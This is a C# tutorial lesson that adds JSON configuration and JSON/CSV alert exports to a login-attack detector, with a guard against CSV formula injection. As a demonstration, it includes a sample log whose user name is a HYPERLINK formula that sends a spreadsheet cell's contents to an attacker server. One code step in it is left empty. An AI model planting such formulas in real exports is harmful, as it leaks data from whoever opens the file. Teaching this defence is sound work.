---
title: "S16: Rule config and export"
group: "Arc 4: Robust and secure"
summary: Rules configured from JSON; alerts exported as JSON and CSV, safely.
---
## Why

Every number that decides what Sentinel reports is written into the code: 5 failures, 10 minutes, 5 accounts, 60 seconds, a 15-minute cooldown, and the paths of the allow and block lists. Changing any of them means editing C# and rebuilding, which the security team can't do and shouldn't have to. Different teams want different settings too: a stricter night shift, a noisier test environment.

And Sentinel's findings only exist as console text and a tab-separated file. The auditors want a spreadsheet, and the incident-response team wants something their tools can read. So:

- **Settings** come from a `sentinel.json` file, read with `System.Text.Json` into records, and checked before anything runs.
- **Exports** are two new sinks (S7's `IAlertSink` again): JSON for programs and CSV for spreadsheets.

CSV hides a security trap. A spreadsheet treats a cell that starts with `=` as a formula, and values in Sentinel's alerts come from log lines that attackers write. That's **CSV injection**, and the CSV sink defends against it.

## Pseudocode

- `sentinel.json`, with comments allowed, for thresholds, windows, the cooldown, list paths, disabled rules and export paths.
- `SentinelConfig` records with a default for every setting. `Load` refuses misspelt settings and impossible values, and says where.
- The rules take their windows as constructor parameters instead of constants.
- `Program` builds the rules from the settings, skips disabled rules (refusing unknown names), and adds the export sinks.
- `JsonAlertSink` writes a JSON array; `CsvAlertSink` writes CSV with quoting and a guard for formula cells.

## Code

This lesson starts from the end of S15, including its challenge.

### Step 1: `sentinel.json`

In the project folder:

```json
// Sentinel's settings. Anything left out uses the default shown in the lesson.
{
  "bruteForce": { "threshold": 5, "windowMinutes": 10 },
  "credentialStuffing": { "accounts": 5, "windowSeconds": 60 },
  "repeatCooldownMinutes": 15,
  "allowlist": "data/allow.txt",
  "blocklist": "data/block.txt",
  "disabledRules": [],
  "export": { "json": "alerts.json", "csv": "alerts.csv" }
}
```

### Step 2: `SentinelConfig.cs`

```csharp
using System.Text.Json;
using System.Text.Json.Serialization;

namespace Sentinel;

// sentinel.json, as C# records. Every property has a default, so a missing file or a missing
// section means "use the defaults", and the file only has to say what's different.
public sealed record SentinelConfig
{
    public BruteForceSettings BruteForce { get; init; } = new();
    public CredentialStuffingSettings CredentialStuffing { get; init; } = new();
    public int RepeatCooldownMinutes { get; init; } = 15;
    public string? Allowlist { get; init; } = "data/allow.txt";
    public string? Blocklist { get; init; } = "data/block.txt";
    public List<string> DisabledRules { get; init; } = [];
    public ExportSettings Export { get; init; } = new();

    // The rules for reading sentinel.json. One shared instance: building options is slow.
    public static readonly JsonSerializerOptions JsonOptions = new()
    {
        PropertyNamingPolicy = JsonNamingPolicy.CamelCase,               // "bruteForce" in the file, BruteForce in C#
        ReadCommentHandling = JsonCommentHandling.Skip,                  // allow // comments: config files need them
        AllowTrailingCommas = true,
        UnmappedMemberHandling = JsonUnmappedMemberHandling.Disallow,    // a misspelt setting is an error, not ignored
    };

    // Reads and checks the file. Returns null and fills `problems` if anything is wrong.
    public static SentinelConfig? Load(string path, List<string> problems)
    {
        SentinelConfig? config;
        try
        {
            config = JsonSerializer.Deserialize<SentinelConfig>(File.ReadAllText(path), JsonOptions);
        }
        catch (JsonException ex)
        {
            // JsonException's message says what's wrong, and usually where: "... Path: $.repeatCooldownMinutes | LineNumber: 4 ..."
            problems.Add($"{path}: {ex.Message}");
            return null;
        }
        if (config is null)
        {
            problems.Add($"{path}: the file holds 'null', not settings");
            return null;
        }
        config.Validate(path, problems);
        return problems.Count == 0 ? config : null;
    }

    // JSON can say "the threshold is -3". Types can't stop that; this can.
    private void Validate(string path, List<string> problems)
    {
        if (BruteForce.Threshold < 1) problems.Add($"{path}: bruteForce.threshold must be 1 or more");
        if (BruteForce.WindowMinutes is < 1 or > 1440) problems.Add($"{path}: bruteForce.windowMinutes must be 1 to 1440");
        if (CredentialStuffing.Accounts < 2) problems.Add($"{path}: credentialStuffing.accounts must be 2 or more");
        if (CredentialStuffing.WindowSeconds is < 1 or > 3600) problems.Add($"{path}: credentialStuffing.windowSeconds must be 1 to 3600");
        if (RepeatCooldownMinutes < 0) problems.Add($"{path}: repeatCooldownMinutes can't be negative");
    }
}

public sealed record BruteForceSettings
{
    public int Threshold { get; init; } = BruteForceRule.DefaultThreshold;
    public int WindowMinutes { get; init; } = 10;
}

public sealed record CredentialStuffingSettings
{
    public int Accounts { get; init; } = CredentialStuffingRule.DefaultAccounts;
    public int WindowSeconds { get; init; } = 60;
}

public sealed record ExportSettings
{
    public string? Json { get; init; }   // write all alerts here as JSON, if set
    public string? Csv { get; init; }    // and/or as CSV
}
```

### Step 3: windows as parameters

`BruteForceRule` keeps its default but takes a window:

```csharp
public sealed class BruteForceRule(int failureThreshold = BruteForceRule.DefaultThreshold, TimeSpan? window = null) : DetectionRule
{
    public const int DefaultThreshold = 5;
    public static readonly TimeSpan DefaultWindow = TimeSpan.FromMinutes(10);

    // meaning: ?? on a nullable TimeSpan: the window given, or the default when none was.
    public TimeSpan Window { get; } = window ?? DefaultWindow;

```

`SuccessAfterFailuresRule` gets the same parameter, `(int failureThreshold = BruteForceRule.DefaultThreshold, TimeSpan? window = null)`, and builds its windows with `new(window ?? BruteForceRule.DefaultWindow, StringComparer.OrdinalIgnoreCase)`. `CredentialStuffingRule` gets both numbers, and a `Describe` that shows them:

```csharp
public sealed class CredentialStuffingRule(int accountThreshold = CredentialStuffingRule.DefaultAccounts, TimeSpan? window = null) : DetectionRule
{
    public const int DefaultAccounts = 5;
    public static readonly TimeSpan DefaultWindow = TimeSpan.FromMinutes(1);

    public int AccountThreshold { get; } = accountThreshold >= 2
        ? accountThreshold
        : throw new ArgumentOutOfRangeException(nameof(accountThreshold), "Stuffing means at least 2 accounts.");
    public TimeSpan Window { get; } = window ?? DefaultWindow;

    // The same window class as brute force, keyed by IP this time. IPAddress compares by value.
    private readonly KeyedWindows<IPAddress, AuthEvent> _failures = new(window ?? DefaultWindow);

    public override string Describe() => $"{base.Describe()}: {AccountThreshold} accounts from one address within {Window.TotalSeconds:0} seconds";
```

(Its `Evaluate` already reads `AccountThreshold`; it now finds the property instead of the old constant.)

### Step 4: `JsonAlertSink.cs` and `CsvAlertSink.cs`

```csharp
using System.Text.Json;
using System.Text.Json.Serialization;

namespace Sentinel;

// All alerts of a scan as one JSON array, for other programs to read.
public sealed class JsonAlertSink(string path) : IAlertSink
{
    private static readonly JsonSerializerOptions Options = new()
    {
        WriteIndented = true,
        PropertyNamingPolicy = JsonNamingPolicy.CamelCase,
        Converters = { new JsonStringEnumConverter() },   // "Severity": "High", not 2
    };

    private readonly List<Alert> _alerts = [];

    public void Write(Alert alert) => _alerts.Add(alert);

    // The whole file is rewritten with this scan's alerts: it's an export, not an evidence log
    // (FileAlertSink, S7, is the one that only ever appends).
    public void Flush() => File.WriteAllText(path, JsonSerializer.Serialize(_alerts, Options));
}
```

```csharp
using System.Text;

namespace Sentinel;

// All alerts of a scan as CSV, for the auditors' spreadsheet.
public sealed class CsvAlertSink(string path) : IAlertSink
{
    private readonly List<Alert> _alerts = [];

    public void Write(Alert alert) => _alerts.Add(alert);

    public void Flush()
    {
        var csv = new StringBuilder();
        csv.AppendLine("time,severity,rule,subject,detail");
        foreach (Alert a in _alerts)
            csv.AppendLine(string.Join(",", a.At.ToString("O"), a.Severity, Cell(a.Title), Cell(a.Subject ?? ""), Cell(a.Detail)));
        File.WriteAllText(path, csv.ToString());
    }

    // One CSV cell, safe to open in a spreadsheet.
    public static string Cell(string value)
    {
        // CSV injection: a spreadsheet treats a cell starting with = + - @ (or tab / carriage return)
        // as a FORMULA, which can fetch URLs or, in older setups, run commands. Values from logs are
        // attacker-controlled, so put a ' in front: the spreadsheet then shows the text as text.
        if (value.Length > 0 && value[0] is '=' or '+' or '-' or '@' or '\t' or '\r')
            value = "'" + value;

        // Standard CSV quoting: wrap in quotes if needed, and double any quote inside.
        bool needsQuotes = value.IndexOfAny([',', '"', '\n', '\r']) >= 0;
        return needsQuotes ? $"\"{value.Replace("\"", "\"\"")}\"" : value;
    }
}
```

### Step 5: `Program.cs`

Replace the threshold reading at the top with:

```csharp
// Settings come from sentinel.json when there is one (S16); a threshold on the command line wins.
List<string> problems = [];
SentinelConfig config = File.Exists("sentinel.json")
    ? SentinelConfig.Load("sentinel.json", problems) ?? new SentinelConfig()
    : new SentinelConfig();
if (problems.Count > 0)
{
    foreach (string problem in problems)
        Console.Error.WriteLine(problem);
    return 1;
}
int threshold = config.BruteForce.Threshold;
if (args.Length > 1 && (!int.TryParse(args[1], out threshold) || threshold < 1))
{
    Console.Error.WriteLine($"The threshold must be a whole number from 1 up, not '{args[1]}'.");
    return 1;
}
```

Replace the allowlist and blocklist loading with:

```csharp
```

Replace `var engine = new RuleEngine([...]);` with:

```csharp
TimeSpan bruteWindow = TimeSpan.FromMinutes(config.BruteForce.WindowMinutes);
List<DetectionRule> allRules =
[
    new BruteForceRule(threshold, bruteWindow),
    new SuccessAfterFailuresRule(threshold, bruteWindow),
    new CredentialStuffingRule(config.CredentialStuffing.Accounts, TimeSpan.FromSeconds(config.CredentialStuffing.WindowSeconds)),
    new ScriptedClientRule(),
    new BlocklistRule(block),
];
// Rules can be switched off by name. A name that matches no rule is a mistake worth stopping for:
// otherwise a typo leaves a rule running that someone believes is off (or the other way round).
foreach (string name in config.DisabledRules)
{
    if (!allRules.Any(r => r.Name.Equals(name, StringComparison.OrdinalIgnoreCase)))
    {
        Console.Error.WriteLine($"sentinel.json: disabledRules names '{name}', but no rule has that name. " +
                                $"Rules: {string.Join(", ", allRules.Select(r => r.Name))}");
        return 1;
    }
}
var engine = new RuleEngine(allRules.Where(r =>
    !config.DisabledRules.Contains(r.Name, StringComparer.OrdinalIgnoreCase)));

```

Use the configured cooldown, `new AlertDeduplicator(TimeSpan.FromMinutes(config.RepeatCooldownMinutes))`, and after the existing sinks add:

```csharp
if (config.Export.Json is { } jsonPath)
    sinks.Add(new JsonAlertSink(jsonPath));
if (config.Export.Csv is { } csvPath)
    sinks.Add(new CsvAlertSink(csvPath));
```

### Step 6: Run it

```text
$ dotnet run
Format: Harbor portal (key=value)
Rules:
  Brute force (Medium): 5 failures within 10 minutes
  Possible account takeover (High): a success after 5+ failures
  Credential stuffing (Medium): 5 accounts from one address within 60 seconds
  Scripted client (Low)
  Login from blocklisted address (High): 3 addresses
...
```

```text
$ cat alerts.json
[
  {
    "severity": "Medium",
    "title": "Brute force",
    "detail": "jsmith, 5 failures in 14s from 203.0.113.45",
    "at": "2026-11-14T08:01:36+00:00",
    "subject": "jsmith"
  },
  ...
]
$ cat alerts.csv
time,severity,rule,subject,detail
2026-11-14T08:01:36.0000000+00:00,Medium,Brute force,jsmith,"jsmith, 5 failures in 14s from 203.0.113.45"
2026-11-14T08:01:40.0000000+00:00,High,Possible account takeover,jsmith,"jsmith, 5 failures then success from 203.0.113.45 (NL)"
2026-11-14T08:04:05.0000000+00:00,Medium,Credential stuffing,192.0.2.200,192.0.2.200 tried 5 accounts in 3s
```

Mistakes in the settings stop the scan with a message that says what and where:

```text
$ dotnet run      # "threshold" misspelt as "thresold"
sentinel.json: The JSON property 'thresold' could not be mapped to any .NET member contained in type 'Sentinel.BruteForceSettings'.

$ dotnet run      # "repeatCooldownMinutes": "fifteen"
sentinel.json: The JSON value could not be converted to System.Int32. Path: $.repeatCooldownMinutes | LineNumber: 4 | BytePositionInLine: 36.

$ dotnet run      # "threshold": -3
sentinel.json: bruteForce.threshold must be 1 or more

$ dotnet run      # "disabledRules": ["Scripted clients"]
sentinel.json: disabledRules names 'Scripted clients', but no rule has that name. Rules: Brute force, Possible account takeover, Credential stuffing, Scripted client, Login from blocklisted address
```

Now the attack on the spreadsheet. Save this as `data/inject.log`: five failures for a "user name" that is a spreadsheet formula:

```text
2026-11-21T10:00:01Z FAIL user==HYPERLINK("http://203.0.113.5/?d="&E2,"Details") ip=198.51.100.44 method=password
2026-11-21T10:00:03Z FAIL user==HYPERLINK("http://203.0.113.5/?d="&E2,"Details") ip=198.51.100.44 method=password
2026-11-21T10:00:05Z FAIL user==HYPERLINK("http://203.0.113.5/?d="&E2,"Details") ip=198.51.100.44 method=password
2026-11-21T10:00:07Z FAIL user==HYPERLINK("http://203.0.113.5/?d="&E2,"Details") ip=198.51.100.44 method=password
2026-11-21T10:00:09Z FAIL user==HYPERLINK("http://203.0.113.5/?d="&E2,"Details") ip=198.51.100.44 method=password
```

```text
$ dotnet run -- data/inject.log
...
[MEDIUM] Brute force: [hidden, length 49], 5 failures in 8s from 198.51.100.44
$ cat alerts.csv
time,severity,rule,subject,detail
2026-11-21T10:00:09.0000000+00:00,Medium,Brute force,"'=hyperlink(""http://203.0.113.5/?d=""&e2,""details"")","[hidden, length 49], 5 failures in 8s from 198.51.100.44"
```

The console hides the name (S10's redaction). The CSV's `subject` column holds the raw value, which is right for an export, but it starts with `'`, so a spreadsheet shows it as text. Without that `'`, the cell would be a live `HYPERLINK` formula: a link labelled "Details" that sends the contents of cell E2 to the attacker's server when an auditor clicks it.

## How it works

### Settings as records

`JsonSerializer.Deserialize<SentinelConfig>` reads the file into the records. The options do the careful work:

- `PropertyNamingPolicy = CamelCase` maps `bruteForce` in the file to `BruteForce` in C#, so both follow their own conventions.
- `ReadCommentHandling = Skip` and `AllowTrailingCommas` make the file friendlier to edit. Strict JSON allows neither, but a config file without comments is a config file nobody understands a year later.
- `UnmappedMemberHandling = Disallow` turns a misspelt setting into an error. The default ignores unknown properties, so `"thresold": 3` would silently keep the threshold at 5, and someone would believe the night shift was stricter than it was.

Every property has a default (`= new()`, `= 15`), so a missing file, a missing section or a missing setting all mean "use the default". The file only says what's different, which keeps it short and keeps the defaults in one place: the code.

### Types can't check everything

`int Threshold` stops `"threshold": "five"`, but not `-3`. `Validate` checks ranges after reading, and collects **all** problems before reporting, so a file with three mistakes takes one fix-and-rerun, not three. Unknown rule names in `disabledRules` are refused for the same reason as misspelt settings: a typo must never silently leave a rule on (or off).

### Two export formats, two audiences

JSON keeps types and structure: `"severity": "High"` (`JsonStringEnumConverter` writes enum names, not numbers), timestamps in ISO 8601 with their offset, and field names a program can rely on. CSV is for people with spreadsheets: flat, and quoted by the rules every spreadsheet understands (wrap a cell containing `,` `"` or a line break in quotes, and double any `"` inside).

### CSV injection

Spreadsheets treat a cell as a formula if it starts with `=`, `+`, `-` or `@`. Formulas can build links that leak other cells (`HYPERLINK`), fetch data from the internet (`WEBSERVICE`, `IMPORTXML` in some apps), and in older setups even start programs. Any CSV cell that contains text from outside (a user name, a user agent, a URL) is a place an attacker can put one. The standard defence, used by `Cell`: put a `'` in front of any value that starts with one of those characters (or a tab or carriage return), which spreadsheets display as plain text.

> [!PITFALL]
> **Escaping isn't the same as quoting.** `"=1+2"` in quotes is still a formula once the spreadsheet removes the quotes. CSV quoting protects the **file's** structure (commas, line breaks); the `'` protects the **reader**. You need both, and they solve different problems.

> [!PITFALL]
> **"It's only the subject column."** Nearly every column holds something from a log. Today the detail text starts with an IP or a redacted name, so it can't start with `=`, but a future rule's detail might begin with a user agent. `Cell` runs on every text cell, not just the ones that look risky now.

> [!NOTE]
> The JSON export overwrites its file each scan, unlike S7's `FileAlertSink`, which only appends. An export is a snapshot for another tool; the append-only file is the evidence trail. Keep the two separate.

> [!INTERVIEW]
> "What is CSV (formula) injection and how do you prevent it?" When untrusted data is exported to CSV and opened in a spreadsheet, cells starting with `=`, `+`, `-`, `@`, tab or carriage return are interpreted as formulas, which can exfiltrate data via links or external calls. Prevent it by prefixing such cells with a single quote (and applying normal CSV quoting), treating every field from untrusted sources as dangerous, and preferring formats like JSON for machine consumers.

> [!CHALLENGE]
> 1. Add `--config FILE` so a team can keep several settings files. Write a `night.json` that only sets the brute-force threshold to 3, disables the scripted-client rule and exports CSV to `night.csv`, and run it on `data/slow.log`. Refuse `--config` with no file name after it.
> 2. Switch `SentinelConfig` to **source-generated** JSON: a `JsonSerializerContext` that writes the reading code at build time, so it works in trimmed or ahead-of-time compiled apps. Then run your `night.json` again and look carefully at what happens.
> 3. Think about it: why put a `'` in front of a dangerous cell instead of removing the `=`?

> [!CHECK]
> - What does `UnmappedMemberHandling = Disallow` protect against?
> - Why does every setting have a default in the code?
> - What's the difference between CSV quoting and the `'` guard?
> - Why are unknown names in `disabledRules` an error?

## Solution: settings files and generated JSON code

Try the challenge before reading this.

**1.** At the top of `Program.cs`, after the other flags:

```csharp
// Challenge 1: --config FILE picks another settings file. A flag with a value: find it, take the
// next argument, and remove both before reading the positional arguments.
string configPath = "sentinel.json";
int configAt = Array.IndexOf(args, "--config");
if (configAt >= 0)
{
    if (configAt + 1 >= args.Length || args[configAt + 1].StartsWith("--"))
    {
        Console.Error.WriteLine("--config needs a file name after it, such as --config night.json");
        return 1;
    }
    configPath = args[configAt + 1];
    if (!File.Exists(configPath))
    {
        Console.Error.WriteLine($"Settings file not found: {configPath}");
        return 1;
    }
    args = [.. args[..configAt], .. args[(configAt + 2)..]];
}
args = [.. args.Where(a => a is not ("--stream" or "--measure" or "--quarantine"))];
var clock = Stopwatch.StartNew();

string path = args.Length > 0 ? args[0] : "data/auth.log";
```

and load `configPath` instead of `"sentinel.json"`. `args[..configAt]` and `args[(configAt + 2)..]` are ranges: everything before `--config`, and everything after its value. `night.json`:

```json
// Night shift: fewer users, so be stricter, and skip the low-value rule.
{
  "bruteForce": { "threshold": 3 },
  "disabledRules": ["Scripted client"],
  "export": { "csv": "night.csv" }
}
```

```text
$ dotnet run -- data/slow.log --config night.json
Format: Harbor portal (key=value)
Rules:
  Brute force (Medium): 3 failures within 10 minutes
  Possible account takeover (High): a success after 3+ failures
  Credential stuffing (Medium): 5 accounts from one address within 60 seconds
  Login from blocklisted address (High): 3 addresses
...
[MEDIUM] Brute force: mgarcia, 3 failures in 6m 0s from 203.0.113.80
[HIGH]   Possible account takeover: mgarcia, 3 failures then success from 203.0.113.80 (NL)
$ dotnet run -- --config
--config needs a file name after it, such as --config night.json
```

Everything `night.json` doesn't mention (the credential-stuffing numbers, the lists, the cooldown) kept its default.

**2.** `SentinelJsonContext.cs`:

```csharp
using System.Text.Json;
using System.Text.Json.Serialization;

namespace Sentinel;

// Challenge 2: the JSON reading code for SentinelConfig, written by a source generator at build time
// instead of worked out by reflection at run time. Faster to start, and it keeps working when the
// app is trimmed or compiled ahead of time (PublishAot), where reflection-based JSON can't.
[JsonSourceGenerationOptions(
    PropertyNamingPolicy = JsonKnownNamingPolicy.CamelCase,
    ReadCommentHandling = JsonCommentHandling.Skip,
    AllowTrailingCommas = true,
    UnmappedMemberHandling = JsonUnmappedMemberHandling.Disallow)]
[JsonSerializable(typeof(SentinelConfig))]
public partial class SentinelJsonContext : JsonSerializerContext;
```

In `Load`, `JsonSerializer.Deserialize(File.ReadAllText(path), SentinelJsonContext.Default.SentinelConfig)`, and the `JsonOptions` field goes (the attribute holds the same options). Run `night.json` again and it **crashes**:

```text
Unhandled exception. System.NullReferenceException: Object reference not set to an instance of an object.
   at Sentinel.SentinelConfig.Validate(String path, List`1 problems)
   at Sentinel.SentinelConfig.Load(String path, List`1 problems)
```

`night.json` has no `credentialStuffing` section. The reflection-based reader left `CredentialStuffing` at its default, `new()`. The generated reader builds the record with an object initializer that sets **every** `init` property, so properties missing from the file got `null`, overwriting their defaults. Changing the settings records' properties from `{ get; init; }` to `{ get; set; }` lets the generated code set only what's in the file, and the defaults survive. A full `sentinel.json` hid the difference completely; only a partial file showed it, which is a good argument for testing with the smallest valid input as well as the full one.

**3.** Removing characters changes the data: the export would no longer say what the log said, and an investigator comparing the two would find a user name that never existed. The `'` is the spreadsheet's own "this is text" marker: the cell shows the original value exactly, it just isn't executed. (Programs reading the CSV with a CSV library see the leading `'`, which is why machine consumers should use the JSON export.)

## Checkpoint

S16 done: a commented `sentinel.json` read into records with strict options and range checks, rules built from settings (with disabled rules checked by name), JSON and CSV exports through the sink interface, and CSV injection handled. Next: **S17, Tailing live logs**.
